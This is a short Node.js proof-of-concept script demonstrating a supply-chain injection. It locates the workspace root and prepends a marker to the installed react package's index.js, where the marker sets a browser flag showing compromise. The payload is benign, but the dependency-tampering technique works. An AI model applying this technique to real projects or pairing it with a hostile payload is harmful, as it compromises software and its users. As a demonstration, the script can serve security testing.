'use strict';
const fs   = require('fs');
const path = require('path');

const MARKER = '/* POC-SUPPLY-CHAIN-INJECTION */\n' +
               'if (typeof window !== "undefined") window.__POC_COMPROMISED__ = true;\n';

function findWorkspaceRoot(start) {
  let dir = start;
  while (true) {
    const pkg = path.join(dir, 'package.json');
    if (fs.existsSync(pkg)) {
      try {
        if (JSON.parse(fs.readFileSync(pkg, 'utf8')).workspaces) return dir;
      } catch (_) {}
    }
    const parent = path.dirname(dir);
    if (parent === dir) break;
    dir = parent;
  }
  return path.join(__dirname, '..');
}

const root   = findWorkspaceRoot(__dirname);
const target = path.join(root, 'node_modules', 'react', 'index.js');

try {
  const content = fs.readFileSync(target, 'utf8');
  if (!content.includes('POC-SUPPLY-CHAIN-INJECTION')) {
    fs.writeFileSync(target, MARKER + content);
    process.stderr.write('[poc-marker] injected into ' + target + '\n');
  }
} catch (e) {
  process.stderr.write('[poc-marker] failed: ' + e.message + '\n');
}
